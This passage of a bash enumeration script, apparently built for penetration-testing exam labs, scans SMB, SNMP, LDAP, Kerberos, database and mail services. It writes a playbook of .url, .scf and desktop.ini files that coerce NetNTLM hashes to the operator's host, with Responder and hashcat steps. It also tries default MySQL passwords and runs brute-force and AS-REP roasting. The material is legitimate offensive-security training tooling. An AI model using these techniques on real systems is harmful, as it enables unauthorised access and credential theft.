        nxc smb "$IP" -u '' -p '' --rid-brute 2>/dev/null | tee ./nxc/smb-rid-brute.txt || true
        log "NXC RID brute → ./nxc/smb-rid-brute.txt"
        grep -qiE "SidTypeUser" ./nxc/smb-rid-brute.txt 2>/dev/null \
            && finding "RID cycling resolved usernames (port 445) → ./445/nxc/smb-rid-brute.txt"
    fi

    info "smbclient — null session share list..."
    cmd "smbclient -L //$IP -N"
    smbclient -L "//$IP" -N 2>/dev/null | tee ./smbclient/shares-null.txt || true
    cmd "smbclient -L //$IP -U 'guest%'"
    smbclient -L "//$IP" -U "guest%" 2>/dev/null | tee ./smbclient/shares-guest.txt || true
    log "smbclient → ./smbclient/shares-*.txt"

    info "smbmap — null session (recursive)..."
    cmd "smbmap -H $IP"
    smbmap -H "$IP" 2>/dev/null | tee ./smbmap/null-session.txt || true
    cmd "smbmap -H $IP -u guest"
    smbmap -H "$IP" -u guest 2>/dev/null | tee ./smbmap/guest-session.txt || true
    log "smbmap → ./smbmap/*"
    grep -qiE "READ, WRITE|READ ONLY|READ, WRITE ONLY|WRITE ONLY" ./smbmap/null-session.txt 2>/dev/null \
        && finding "smbmap null-session readable/writable shares (port 445) → ./445/smbmap/null-session.txt"

    # ── Writable share → client-side NetNTLM hash-capture LEAD (advisory only) ──
    # A share you can WRITE to lets you plant a file that forces any user who browses
    # that directory to authenticate back to you over SMB; you capture the NetNTLMv2
    # with Responder and crack it OFFLINE. This writes a manual playbook and flags the
    # lead — it drops NOTHING itself (planting a payload is exploitation, out of this
    # script's lane). Operator runs it by hand. See notes: 02-Exploitation/client side attacks.
    local SMB_WRITABLE=false
    grep -qiE 'WRITE'                 ./nxc/smb-null-shares.txt   2>/dev/null && SMB_WRITABLE=true
    grep -qiE 'WRITE'                 ./nxc/smb-guest-shares.txt  2>/dev/null && SMB_WRITABLE=true
    grep -qiE 'READ, WRITE|WRITE ONLY' ./smbmap/null-session.txt  2>/dev/null && SMB_WRITABLE=true
    grep -qiE 'READ, WRITE|WRITE ONLY' ./smbmap/guest-session.txt 2>/dev/null && SMB_WRITABLE=true
    if [[ "$SMB_WRITABLE" == true ]]; then
        mkdir -p ./clientside
        local LHOST
        LHOST=$(ip route get "$IP" 2>/dev/null | grep -oP 'src \K[0-9.]+' | head -1)
        LHOST="${LHOST:-<your-tun0-ip>}"
        cat > ./clientside/hash-capture-playbook.txt <<EOF
WRITABLE SMB share on ${IP} — client-side NetNTLM hash-capture lead
(see your notes: 02-Exploitation/client side attacks)

Confirmed writable from:  ./445/nxc/smb-*-shares.txt  and/or  ./445/smbmap/*-session.txt
Your capture IP (LHOST):  ${LHOST}

=== Idea ===
Plant a file in the writable share that references a UNC path back to YOU. When a
user (or a scheduled process) browses that folder, Windows auto-authenticates to
your host over SMB. Responder captures the NetNTLMv2; you crack it offline. No
password is ever sent to the target — this is a coercion + offline-crack, not a spray.

=== 1. Start the listener (on YOUR box) ===
    sudo responder -I tun0 -wv
    # watch for "[SMB] NTLMv2-SSP Hash" — save it to hash.txt

=== 2. Plant ONE or more of these in the writable share ===
Name them with a leading "@" or "~" so they sort to the TOP and get rendered first.

  --- @hash.url  (Internet Shortcut — IconFile UNC, very reliable) ---
    [InternetShortcut]
    URL=http://${LHOST}/
    IconIndex=0
    IconFile=\\\\${LHOST}\\share\\icon.ico

  --- @hash.scf  (legacy Explorer icon trigger — older Windows only) ---
    [Shell]
    Command=2
    IconFile=\\\\${LHOST}\\share\\icon.ico
    [Taskbar]
    Command=ToggleDesktop

  --- desktop.ini  (coerces when the folder itself is opened) ---
    [.ShellClassInfo]
    IconResource=\\\\${LHOST}\\share\\icon.ico

  --- @hash.lnk  (shortcut with UNC icon — generate on Windows/PowerShell) ---
    # easiest: use ntlm_theft to emit all file types at once:
    #   python3 ntlm_theft.py -g all -s ${LHOST} -f @hash
    #   (produces .lnk .url .scf .rtf .xml .htm .docx .xlsx .m3u ... — copy the
    #    relevant ones into the share)

=== 3. If it's a DOCUMENT library (users open Office/HTA from it) ===
Drop a document that fetches a remote (UNC) resource — same coercion, richer lures:
    - .docx with a remote template / remote image  (ntlm_theft -g all covers this)
    - .xlsx / .rtf external reference
    - .htm with <img src="file://${LHOST}/x">
    - HTA / VBA macro doc ONLY where that fits the engagement scope — these are
      client-side CODE execution, not just hash capture; treat as a separate step.

=== 4. Crack offline (exam-legal) ===
    hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
    # NetNTLMv2 = mode 5600. Cracked creds → reuse against SMB/WinRM/etc.

=== Notes ===
  - SCF/desktop.ini icon coercion is patched on current Windows — .url + .lnk + the
    Office remote-template route are the durable ones. Try several.
  - Nothing fires until a USER browses the share. On a standalone with no interactive
    user this may never trigger — weigh it against other footholds.
EOF
        finding "SMB WRITABLE share (port 445) → plant a client-side hash-capture file (SCF/URL/LNK/desktop.ini, or HTA/VBA/Office for doc libraries) & catch NetNTLMv2 with Responder — manual playbook → ./445/clientside/hash-capture-playbook.txt (notes: 02-Exploitation/client side attacks)"
    fi

    info "enum4linux-ng — full SMB/RPC/NFS enumeration (background)..."
    cmd "enum4linux-ng -A $IP  (backgrounded → ./enum4linux/full-enum.txt)"
    enum4linux-ng -A "$IP" > ./enum4linux/full-enum.txt 2>&1 &
    BG_PIDS+=("$!")
    BG_DESCS+=("enum4linux-ng → ./enum4linux/full-enum.txt")
    info "enum4linux-ng running [PID: $!]"
fi

# ─── SNMP (161 — UDP, but nmap TCP may also flag it) ─────────────────────────
if has_port 161; then
    section "SNMP — Port 161"
    pdir 161
    mkdir -p ./snmp

    info "Nmap SNMP scripts..."
    cmd "sudo nmap -sU -p 161 --script snmp-info,snmp-sysdescr,snmp-processes,snmp-netstat -sV $IP -oA ./nmap/snmp-scripts"
    sudo nmap -sU -p 161 \
        --script snmp-info,snmp-sysdescr,snmp-processes,snmp-netstat \
        -sV "$IP" -oA ./nmap/snmp-scripts
    log "Nmap SNMP → ./nmap/snmp-scripts.*"

    info "onesixtyone — community string brute force..."
    if [[ -f "$SNMP_WL" ]]; then
        cmd "onesixtyone -c $SNMP_WL $IP"
        onesixtyone -c "$SNMP_WL" "$IP" 2>/dev/null | tee ./snmp/community-strings.txt || true
    else
        cmd "onesixtyone -c /dev/stdin $IP <<< 'public private community manager'"
        onesixtyone -c /dev/stdin "$IP" <<< "public
private
community
manager" 2>/dev/null | tee ./snmp/community-strings.txt || true
    fi
    log "onesixtyone → ./snmp/community-strings.txt"
    # onesixtyone prints "IP [community] sysDescr" only on a valid community string.
    grep -qE '\[.+\]' ./snmp/community-strings.txt 2>/dev/null \
        && finding "SNMP community string(s) found (port 161) → ./161/snmp/community-strings.txt"

    # SNMPwalk v1 — narrow to community strings onesixtyone already confirmed valid
    # (its output is "IP [community] sysDescr" only on a hit). Walking strings it
    # just showed don't work is redundant traffic against the target for nothing;
    # fall back to the full static list if onesixtyone found none (missing binary/
    # wordlist, or genuinely no valid string) so we don't regress to zero coverage.
    WALK_COMMS=$(grep -oP '(?<=\[)[^]]+(?=\])' ./snmp/community-strings.txt 2>/dev/null | sort -u)
    if [[ -z "$WALK_COMMS" ]]; then
        WALK_COMMS=$'public\nprivate\ncommunity\nmanager'
        info "SNMPwalk v1 — no onesixtyone hits, falling back to common community strings..."
    else
        info "SNMPwalk v1 — confirmed-valid community string(s) only..."
    fi
    # Walk from the root OID (.1) explicitly. With no OID, net-snmp defaults the
    # walk root to .1.3.6.1.2.1 (mib-2), which SKIPS the enterprises subtree
    # (.1.3.6.1.4.1) — so host-specific gold like NET-SNMP-EXTEND-MIB
    # (.1.3.6.1.4.1.8072.1.3.2: configured scripts + their output) is silently
    # missed. ".1" covers the whole tree; it's the difference between the default
    # walk and an explicit-root snmpbulkwalk.
    while IFS= read -r COMM; do
        [[ -z "$COMM" ]] && continue
        cmd "snmpwalk -c $COMM -v1 $IP .1  (→ ./snmp/walk-v1-${COMM}.txt)"
        snmpwalk -c "$COMM" -v1 "$IP" .1 2>/dev/null \
            | tee "./snmp/walk-v1-${COMM}.txt" > /dev/null || true
    done <<< "$WALK_COMMS"
    log "SNMPwalk v1 → ./snmp/walk-v1-*.txt"

    info "SNMPwalk v2c — public (often returns more data)..."
    cmd "snmpwalk -c public -v 2c $IP .1  (→ ./snmp/walk-v2c-public.txt)"
    snmpwalk -c public -v 2c "$IP" .1 2>/dev/null \
        | tee ./snmp/walk-v2c-public.txt > /dev/null || true
    log "SNMPwalk v2c → ./snmp/walk-v2c-public.txt"

    # NET-SNMP-EXTEND-MIB (.1.3.6.1.4.1.8072.1.3.2) exposes operator-configured
    # "extend" scripts and their output — frequently leaks usernames, paths and
    # intended actions (e.g. a RESET_PASSWD helper). nsExtendCommand lives at
    # ...8072.1.3.2.2.1.2; surface each configured command as a finding.
    EXTEND_CMDS=$(grep -hE '8072\.1\.3\.2\.2\.1\.2\.' ./snmp/walk-v1-*.txt ./snmp/walk-v2c-public.txt 2>/dev/null \
        | sed -E 's/.*= STRING:[[:space:]]*//' | sort -u)
    if [[ -n "$EXTEND_CMDS" ]]; then
        finding "SNMP NET-SNMP-EXTEND-MIB scripts configured (port 161) → ./161/snmp/walk-*.txt"
        while IFS= read -r XC; do
            [[ -z "$XC" ]] && continue
            finding "  SNMP extend command: $XC"
        done <<< "$EXTEND_CMDS"
    fi
fi

# ─── LDAP (389 / 636) ────────────────────────────────────────────────────────
if has_port 389 || has_port 636; then
    section "LDAP — Ports 389/636"
    pdir 389
    mkdir -p ./ldap

    info "Nmap LDAP scripts..."
    cmd "nmap -p 389,636 --script ldap-rootdse,ldap-search -sV $IP -oA ./nmap/ldap-scripts"
    nmap -p 389,636 --script ldap-rootdse,ldap-search -sV "$IP" -oA ./nmap/ldap-scripts
    log "Nmap LDAP → ./nmap/ldap-scripts.*"

    info "ldapsearch — anonymous bind (naming contexts)..."
    cmd "ldapsearch -x -H ldap://$IP -b '' -s base namingContexts"
    ldapsearch -x -H "ldap://$IP" -b "" -s base namingContexts 2>/dev/null \
        | tee ./ldap/naming-contexts.txt || true
    log "ldapsearch → ./ldap/naming-contexts.txt"

    # Vendor fingerprint from rootDSE — OpenLDAP uses a different schema/syntax
    # (posixAccount/posixGroup, uid/memberUid) than AD (user/sAMAccountName/member),
    # so later queries in this block branch on it.
    local LDAP_VENDOR="unknown"
    if grep -qiE 'OpenLDAProotDSE|vendorName: OpenLDAP' ./nmap/ldap-scripts.nmap 2>/dev/null; then
        LDAP_VENDOR="openldap"
        log "LDAP vendor: OpenLDAP (rootDSE) — using posixAccount/posixGroup enumeration syntax."
        # Deliberately loud (not just a `finding` line) — this changes which tool the
        # operator should reach for next if/when they get a credential: the dedicated
        # credentialed-OpenLDAP script (OSCP_OpenLDAPEnum/ldap_enum.bash), not ad_enum.bash
        # (that one is Windows-AD-only — Kerberos/BloodHound/ADCS — and does not apply here).
        echo -e "${RED}${BOLD}[!!!] OpenLDAP detected on port 389/636 — this is NOT an AD DC.${NC}"
        echo -e "${RED}${BOLD}[!!!] If/when you get valid credentials, run OSCP_OpenLDAPEnum/ldap_enum.bash against ${IP} for authenticated enumeration.${NC}"
        finding "OpenLDAP detected (port 389) — not AD; re-run OSCP_OpenLDAPEnum/ldap_enum.bash with credentials if/when you have them"
    elif grep -qiE 'rootDomainNamingContext|supportedCapabilities' ./nmap/ldap-scripts.nmap 2>/dev/null; then
        LDAP_VENDOR="ad"
    fi

    # Prefer the REAL base DN the server just reported over guessing one from
    # $DOMAIN — a standalone OpenLDAP box usually has no AD realm for the
    # auto-detect logic to find, so a $DOMAIN-only guess would skip the dump
    # below entirely on exactly the boxes this is meant to help with.
    local BASE_DN
    BASE_DN=$(grep -ioE '^namingContexts: .+' ./ldap/naming-contexts.txt 2>/dev/null \
        | head -1 | sed -E 's/^namingContexts: //I')
    if [[ -z "$BASE_DN" && -n "$DOMAIN" ]]; then
        # Convert domain to DN format (target.htb → dc=target,dc=htb)
        BASE_DN=$(echo "$DOMAIN" | sed 's/\./,dc=/g; s/^/dc=/')
    fi

    if [[ -n "$BASE_DN" ]]; then
        info "ldapsearch — anonymous enumeration (base: $BASE_DN)..."
        cmd "ldapsearch -x -H ldap://$IP -b '$BASE_DN'"
        ldapsearch -x -H "ldap://$IP" -b "$BASE_DN" 2>/dev/null \
            | tee ./ldap/anon-enum.txt || true
        log "ldapsearch anon enum → ./ldap/anon-enum.txt"

        # userPassword exposed over an anonymous bind is a direct hit (plaintext
        # or a crackable hash) on either vendor — flag it; nothing here ever
        # authenticates with it.
        grep -qi '^userPassword:' ./ldap/anon-enum.txt 2>/dev/null \
            && finding "LDAP anonymous bind exposes userPassword attribute(s) (port 389) → ./389/ldap/anon-enum.txt"

        if [[ "$LDAP_VENDOR" == "openldap" ]]; then
            info "ldapsearch — OpenLDAP posixAccount/posixGroup enumeration..."
            cmd "ldapsearch -x -H ldap://$IP -b '$BASE_DN' '(objectClass=posixAccount)' uid uidNumber gidNumber homeDirectory loginShell"
            ldapsearch -x -H "ldap://$IP" -b "$BASE_DN" '(objectClass=posixAccount)' \
                uid uidNumber gidNumber homeDirectory loginShell 2>/dev/null \
                | tee ./ldap/openldap-users.txt || true
            cmd "ldapsearch -x -H ldap://$IP -b '$BASE_DN' '(objectClass=posixGroup)' cn gidNumber memberUid"
            ldapsearch -x -H "ldap://$IP" -b "$BASE_DN" '(objectClass=posixGroup)' \
                cn gidNumber memberUid 2>/dev/null \
                | tee ./ldap/openldap-groups.txt || true
            log "OpenLDAP posix enum → ./ldap/openldap-{users,groups}.txt"

            grep -qi '^uid: ' ./ldap/openldap-users.txt 2>/dev/null \
                && finding "OpenLDAP posixAccount users enumerated (port 389) → ./389/ldap/openldap-users.txt"
        fi
    else
        warn "No base DN (empty naming context, no DOMAIN set) — skipping LDAP anon dump."
    fi
fi

# ─── Active Directory DC enumeration (88 + 389/3268) ─────────────────────────
# Fires on an AD-shaped host (Kerberos + LDAP). Pure enumeration: nxc null-session
# LDAP dumps and building the anon user harvest (./ad/users-harvested.txt). NOTE:
# AS-REP roasting does NOT happen here — it is deferred to the KERBEROS block so it
# runs AFTER kerbrute has validated usernames (GetNPUsers is then fed only confirmed
# names, never the raw wordlist). See asrep_roast() for the ordering rationale.
# All tools target the DC by IP (-dc-ip/$IP), so this works even for a standalone
# DC whose name collides in /etc/hosts. A standalone can be a DC on its own, scored
# in isolation — don't assume a pivot or shared creds just because AD ports are open.
if has_port 88 && { has_port 389 || has_port 3268; }; then
    section "ACTIVE DIRECTORY — DC Enumeration"
    pdir 88
    mkdir -p ./ad

    if [[ -z "$DOMAIN" ]]; then
        warn "AD host detected but no DOMAIN/realm set — re-run with the realm (e.g. oscp.exam) for AS-REP + LDAP user enum."
    fi

    # nxc LDAP null-session enumeration (users, groups, password policy).
    if command -v nxc &>/dev/null; then
        info "nxc ldap — null-session users / groups / password policy..."
        cmd "nxc ldap $IP -u '' -p '' --users"
        nxc ldap "$IP" -u '' -p '' --users          2>/dev/null | tee ./ad/ldap-users.txt || true
        cmd "nxc ldap $IP -u '' -p '' --groups"
        nxc ldap "$IP" -u '' -p '' --groups         2>/dev/null | tee ./ad/ldap-groups.txt || true
        cmd "nxc ldap $IP -u '' -p '' --password-policy"
        nxc ldap "$IP" -u '' -p '' --password-policy 2>/dev/null | tee ./ad/ldap-passpol.txt || true
        log "nxc ldap → ./ad/ldap-*.txt"
    fi

    # Build a harvested userlist from what earlier blocks already found (rpcclient
    # null-session users, kerbrute valid users, nxc LDAP users), newest wins.
    : > ./ad/users-harvested.txt
    grep -oiE 'user:\[[^]]+\]' "$IPDIR/445/rpcclient/null-enum.txt" 2>/dev/null \
        | sed -E 's/user:\[([^]]+)\]/\1/I' >> ./ad/users-harvested.txt || true
    grep -i "VALID USERNAME" "$IPDIR/88/kerberos/userenum.txt" 2>/dev/null \
        | grep -oE '[A-Za-z0-9._-]+@' | tr -d '@' >> ./ad/users-harvested.txt || true
    # nxc ldap --users output is "LDAP <ip> <port> <host> <field...>"; the real
    # usernames live in column 5. Column 1 is always the literal "LDAP", so the
    # old `$1` parse injected "LDAP" as a phantom user on every AD box (even when
    # the null-session enum returned nothing). Drop nxc status/banner lines
    # ([*]/[+]/[-]) and the "-Username-"/"-Group-" header rows, then take $5.
    grep -avE '\[[*+-]\]' ./ad/ldap-users.txt 2>/dev/null \
        | awk 'NF>=5 {print $5}' \
        | grep -E '^[A-Za-z0-9._$-]+$' | grep -vE '^-' >> ./ad/users-harvested.txt || true
    sort -u -o ./ad/users-harvested.txt ./ad/users-harvested.txt 2>/dev/null || true

    # AS-REP roasting is deliberately NOT run here. On a fresh run kerbrute (the
    # KERBEROS block, below) has not validated any usernames yet, so the only list
    # this block could roast is the anon harvest — usually empty on a locked-down
    # DC. The old code fell back to the 10M-line xato wordlist, and GetNPUsers then
    # emitted one KDC_ERR_C_PRINCIPAL_UNKNOWN per nonexistent name (the error
    # flood). Roasting is deferred to the KERBEROS block, which roasts the
    # *validated* set (anon harvest + kerbrute hits) via asrep_roast() — kerbrute
    # validates first, GetNPUsers roasts second. See asrep_roast() for the why.

    # Only a real finding when the enum returned actual user rows — not when the
    # file holds nothing but nxc banner/error lines (same column-5 parse as above).
    if grep -avE '\[[*+-]\]' ./ad/ldap-users.txt 2>/dev/null \
         | awk 'NF>=5 {print $5}' | grep -E '^[A-Za-z0-9._$-]+$' | grep -qvE '^-'; then
        finding "AD users enumerated via null-session LDAP (port 389) → ./88/ad/ldap-users.txt"
    fi
fi

# ─── NFS / RPC (111 / 2049) ──────────────────────────────────────────────────
if has_port 2049 || has_port 111; then
    section "NFS / RPC — Ports 111/2049"
    pdir 2049
    mkdir -p ./nfs

    info "Nmap NFS/RPC scripts..."
    cmd "nmap -p 111,2049 --script nfs-ls,nfs-showmount,nfs-statfs,rpcinfo -sV $IP -oA ./nmap/nfs-scripts"
    nmap -p 111,2049 \
        --script nfs-ls,nfs-showmount,nfs-statfs,rpcinfo \
        -sV "$IP" -oA ./nmap/nfs-scripts
    log "Nmap NFS → ./nmap/nfs-scripts.*"

    info "showmount — NFS exports..."
    cmd "showmount -e $IP"
    showmount -e "$IP" 2>/dev/null | tee ./nfs/exports.txt || true
    log "showmount → ./nfs/exports.txt"

    info "rpcinfo — RPC services..."
    cmd "rpcinfo -p $IP"
    rpcinfo -p "$IP" 2>/dev/null | tee ./nfs/rpcinfo.txt || true
    log "rpcinfo → ./nfs/rpcinfo.txt"
fi

# ─── MySQL (3306) ────────────────────────────────────────────────────────────
if has_port 3306; then
    section "MySQL — Port 3306"
    pdir 3306
    info "Nmap MySQL scripts..."
    cmd "nmap -p 3306 --script mysql-info,mysql-enum,mysql-empty-password,mysql-databases -sV $IP -oA ./nmap/mysql-scripts"
    nmap -p 3306 \
        --script mysql-info,mysql-enum,mysql-empty-password,mysql-databases \
        -sV "$IP" -oA ./nmap/mysql-scripts
    log "Nmap MySQL → ./nmap/mysql-scripts.*"

    info "Testing common MySQL credentials..."
    mkdir -p ./mysql
    cmd "for c in root: root:root root:password root:mysql root:123456; do mysql -h $IP -u root -p<pass> -e 'SELECT VERSION();'; done  (default-cred check → ./mysql/valid-credentials.txt)"
    for cred in "root:" "root:root" "root:password" "root:mysql" "root:123456"; do
        user="${cred%%:*}"; pass="${cred##*:}"
        timeout 3 mysql -h "$IP" -u "$user" -p"$pass" -e "SELECT VERSION();" 2>/dev/null \
            && echo "SUCCESS: $cred" | tee -a ./mysql/valid-credentials.txt || true
    done
    [[ -s ./mysql/valid-credentials.txt ]] && finding "Valid MySQL creds → ./mysql/valid-credentials.txt"
fi

# ─── MSSQL (1433) ────────────────────────────────────────────────────────────
if has_port 1433; then
    section "MSSQL — Port 1433"
    pdir 1433
    info "Nmap MSSQL scripts..."
    cmd "nmap -p 1433 --script ms-sql-info,ms-sql-config,ms-sql-empty-password,ms-sql-ntlm-info -sV $IP -oA ./nmap/mssql-scripts"
    nmap -p 1433 \
        --script ms-sql-info,ms-sql-config,ms-sql-empty-password,ms-sql-ntlm-info \
        -sV "$IP" -oA ./nmap/mssql-scripts
    log "Nmap MSSQL → ./nmap/mssql-scripts.*"
fi

# ─── RDP (3389) ──────────────────────────────────────────────────────────────
if has_port 3389; then
    section "RDP — Port 3389"
    pdir 3389
    info "Nmap RDP scripts..."
    cmd "nmap -p 3389 --script rdp-enum-encryption,rdp-vuln-ms12-020 -sV $IP -oA ./nmap/rdp-scripts"
    nmap -p 3389 \
        --script rdp-enum-encryption,rdp-vuln-ms12-020,rdp-enum-encryption \
        -sV "$IP" -oA ./nmap/rdp-scripts
    log "Nmap RDP → ./nmap/rdp-scripts.*"
fi

# ─── WinRM (5985 / 5986) ─────────────────────────────────────────────────────
if has_port 5985 || has_port 5986; then
    section "WinRM — Ports 5985/5986"
    pdir 5985
    mkdir -p ./curl

    info "Nmap WinRM check..."
    cmd "nmap -p 5985,5986 --script http-auth-finder -sV $IP -oA ./nmap/winrm-scripts"
    nmap -p 5985,5986 --script http-auth-finder -sV "$IP" -oA ./nmap/winrm-scripts
    log "Nmap WinRM → ./nmap/winrm-scripts.*"

    info "curl — WinRM endpoint check..."
    cmd "curl -s http://$IP:5985/wsman"
    curl -s "http://$IP:5985/wsman" 2>/dev/null | tee ./curl/winrm-check.txt || true
    log "WinRM curl → ./curl/winrm-check.txt"
fi

# ─── Redis (6379) ────────────────────────────────────────────────────────────
if has_port 6379; then
    section "Redis — Port 6379"
    pdir 6379
    info "Nmap Redis scripts..."
    cmd "nmap -p 6379 --script redis-info -sV $IP -oA ./nmap/redis-scripts"
    nmap -p 6379 --script redis-info -sV "$IP" -oA ./nmap/redis-scripts
    log "Nmap Redis → ./nmap/redis-scripts.*"

    info "redis-cli — unauthenticated info + key dump..."
    cmd "redis-cli -h $IP info"
    redis-cli -h "$IP" info 2>/dev/null   | tee ./nmap/redis-info.txt || true
    cmd "redis-cli -h $IP KEYS '*'"
    redis-cli -h "$IP" KEYS '*' 2>/dev/null | tee ./nmap/redis-keys.txt || true
    log "Redis → ./nmap/redis-info.txt + redis-keys.txt"
fi

# ─── Rsync (873) ─────────────────────────────────────────────────────────────
if has_port 873; then
    section "Rsync — Port 873"
    pdir 873
    mkdir -p ./rsync

    info "Nmap Rsync scripts..."
    cmd "nmap -p 873 --script rsync-list-modules -sV $IP -oA ./nmap/rsync-scripts"
    nmap -p 873 --script rsync-list-modules -sV "$IP" -oA ./nmap/rsync-scripts
    log "Nmap Rsync → ./nmap/rsync-scripts.*"

    info "rsync — list available modules..."
    cmd "rsync rsync://$IP/"
    rsync rsync://"$IP"/ 2>/dev/null | tee ./rsync/modules.txt || true
    log "rsync modules → ./rsync/modules.txt"
fi

# ─── PostgreSQL (5432) ───────────────────────────────────────────────────────
if has_port 5432; then
    section "PostgreSQL — Port 5432"
    pdir 5432
    info "Nmap PostgreSQL scripts..."
    cmd "nmap -p 5432 --script pgsql-brute -sV $IP -oA ./nmap/pgsql-scripts"
    nmap -p 5432 --script pgsql-brute -sV "$IP" -oA ./nmap/pgsql-scripts
    log "Nmap PostgreSQL → ./nmap/pgsql-scripts.*"
fi

# ─── Telnet (23) ─────────────────────────────────────────────────────────────
if has_port 23; then
    section "TELNET — Port 23"
    pdir 23
    mkdir -p ./telnet
    info "Nmap Telnet scripts..."
    cmd "nmap -p 23 --script telnet-encryption,telnet-ntlm-info -sV $IP -oA ./nmap/telnet-scripts"
    nmap -p 23 --script telnet-encryption,telnet-ntlm-info -sV "$IP" -oA ./nmap/telnet-scripts
    info "Telnet banner grab..."
    cmd "timeout 5 telnet $IP 23"
    timeout 5 telnet "$IP" 23 2>/dev/null | tee ./telnet/banner.txt || true
    log "Telnet → ./telnet/banner.txt"
fi

# ─── Finger (79) ─────────────────────────────────────────────────────────────
if has_port 79; then
    section "FINGER — Port 79"
    pdir 79
    mkdir -p ./finger
    info "Nmap Finger scripts..."
    cmd "nmap -p 79 --script finger -sV $IP -oA ./nmap/finger-scripts"
    nmap -p 79 --script finger -sV "$IP" -oA ./nmap/finger-scripts
    info "Testing common usernames..."
    cmd "for u in root admin test guest www-data nobody; do finger \$u@$IP; done  (→ ./finger/users.txt)"
    for user in root admin test guest www-data nobody; do
        echo "=== $user ===" >> ./finger/users.txt
        timeout 3 finger "$user@$IP" 2>/dev/null >> ./finger/users.txt || true
    done
    log "Finger → ./finger/users.txt"
fi

# ─── Kerberos (88) ───────────────────────────────────────────────────────────
if has_port 88; then
    section "KERBEROS — Port 88"
    pdir 88
    mkdir -p ./kerberos
    info "Nmap Kerberos scripts..."
    cmd "nmap -p 88 --script krb5-enum-users -sV $IP -oA ./nmap/krb5-scripts"
    nmap -p 88 --script krb5-enum-users -sV "$IP" -oA ./nmap/krb5-scripts
    log "Kerberos → ./nmap/krb5-scripts.*"

    # kerbrute userenum (item 7) — validates which usernames exist via Kerberos
    # pre-auth. ENUMERATION ONLY: this mode sends NO passwords (no passwordspray /
    # bruteuser). Needs a realm (DOMAIN), the kerbrute binary, and a username list.
    #
    # Skip-if-already-known: the AD-DC block (above, runs first) already harvests
    # usernames from UNAUTHENTICATED sources — rpcclient null-session enumdomusers,
    # nxc LDAP null-session --users, ldapsearch anonymous bind — into
    # ./ad/users-harvested.txt. If anonymous enumeration already yielded confirmed
    # usernames, re-deriving the same list via kerbrute's Kerberos pre-auth probing
    # is redundant AS-REQ traffic/log noise against the DC for no new information.
    # --force bypasses this skip (re-validates via kerbrute regardless).
    #
    # Threshold: only skip when anon enumeration produced a *substantive* list
    # (>= KERBRUTE_SKIP_MIN names). A thin result — e.g. a single name scraped
    # from an anonymous LDAP bind — is weak evidence that enumeration was
    # complete, so fall through to kerbrute rather than suppress it on 1-4 names.
    KERBRUTE_SKIP_MIN=5
    HARVESTED_USERS="./ad/users-harvested.txt"
    HARVESTED_COUNT=$([[ -s "$HARVESTED_USERS" ]] && wc -l < "$HARVESTED_USERS" || echo 0)
    if [[ "$FORCE" == false && "$HARVESTED_COUNT" -ge "$KERBRUTE_SKIP_MIN" ]]; then
        log "[skip] kerbrute userenum — anonymous AD enumeration already confirmed ${HARVESTED_COUNT} username(s) (>= ${KERBRUTE_SKIP_MIN}) → ./88/ad/users-harvested.txt (use --force to run kerbrute anyway)"
        cp -f "$HARVESTED_USERS" ./kerberos/userenum-from-anon-enum.txt 2>/dev/null || true
    elif [[ -z "$DOMAIN" ]]; then
        warn "Kerberos detected but no DOMAIN set — re-run with the realm for kerbrute userenum."
    elif ! command -v kerbrute &>/dev/null; then
        warn "Kerberos detected — kerbrute not installed; manual: kerbrute userenum -d $DOMAIN --dc $IP <userlist>"
    elif [[ -z "$KERB_USERLIST" || ! -f "$KERB_USERLIST" ]]; then
        warn "Kerberos detected — no kerbrute username list found (${KERB_USERLIST:-none of the default candidates existed}); set KERB_USERLIST to a small AD username list (e.g. /usr/share/seclists/Usernames/Names/names.txt)."
    elif [[ "$(wc -l < "$KERB_USERLIST" 2>/dev/null || echo 0)" -gt "$KERB_MAX_USERS" ]]; then
        warn "Kerberos detected — username list $KERB_USERLIST has $(wc -l < "$KERB_USERLIST") entries (> ${KERB_MAX_USERS} cap). REFUSING to run kerbrute: one AS-REQ per name is hours of traffic against the DC (the 10M dump crashed a target). Point KERB_USERLIST at a smaller AD list (e.g. /usr/share/seclists/Usernames/Names/names.txt), or raise KERB_MAX_USERS in enum.conf if you truly mean to."
    else
        [[ "$HARVESTED_COUNT" -gt 0 ]] && info "anon AD enumeration yielded only ${HARVESTED_COUNT} name(s) (< ${KERBRUTE_SKIP_MIN}) — running kerbrute to enumerate further."
        info "kerbrute userenum (username enumeration only, no passwords)..."
        cmd "kerbrute userenum -d $DOMAIN --dc $IP $KERB_USERLIST"
        kerbrute userenum -d "$DOMAIN" --dc "$IP" "$KERB_USERLIST" \
            2>/dev/null | tee ./kerberos/userenum.txt || true
        log "kerbrute → ./kerberos/userenum.txt"
        grep -qi "VALID USERNAME" ./kerberos/userenum.txt 2>/dev/null \
            && finding "kerbrute found valid AD usernames (port 88) → ./88/kerberos/userenum.txt"
    fi

    # AS-REP roast the VALIDATED user set — anon harvest plus any kerbrute hits.
    # This runs AFTER kerbrute by design: GetNPUsers is fed only confirmed names,
    # never the raw wordlist, so there is no KDC_ERR_C_PRINCIPAL_UNKNOWN flood.
    # Merge kerbrute's "VALID USERNAME" results into the harvest, then roast.
    # asrep_roast() no-ops cleanly when there is no DOMAIN, no impacket-GetNPUsers,
    # or no validated users to roast.
    mkdir -p ./ad
    if [[ -f ./kerberos/userenum.txt ]]; then
        grep -i "VALID USERNAME" ./kerberos/userenum.txt 2>/dev/null \
            | grep -oE '[A-Za-z0-9._-]+@' | tr -d '@' >> ./ad/users-harvested.txt || true
        sort -u -o ./ad/users-harvested.txt ./ad/users-harvested.txt 2>/dev/null || true
    fi
    asrep_roast ./ad/users-harvested.txt
fi

# ─── POP3 (110) ──────────────────────────────────────────────────────────────
if has_port 110; then
    section "POP3 — Port 110"
    pdir 110
    info "Nmap POP3 scripts..."
    cmd "nmap -p 110 --script pop3-brute,pop3-capabilities -sV $IP -oA ./nmap/pop3-scripts"
    nmap -p 110 --script pop3-brute,pop3-capabilities -sV "$IP" -oA ./nmap/pop3-scripts
    log "POP3 → ./nmap/pop3-scripts.*"
fi

# ─── IMAP (143) ──────────────────────────────────────────────────────────────
if has_port 143; then
    section "IMAP — Port 143"
    pdir 143
    info "Nmap IMAP scripts..."
    cmd "nmap -p 143 --script imap-brute,imap-capabilities -sV $IP -oA ./nmap/imap-scripts"
    nmap -p 143 --script imap-brute,imap-capabilities -sV "$IP" -oA ./nmap/imap-scripts
    log "IMAP → ./nmap/imap-scripts.*"
fi

# ─── POP3S (995) ─────────────────────────────────────────────────────────────
if has_port 995; then
    section "POP3S — Port 995"
    pdir 995
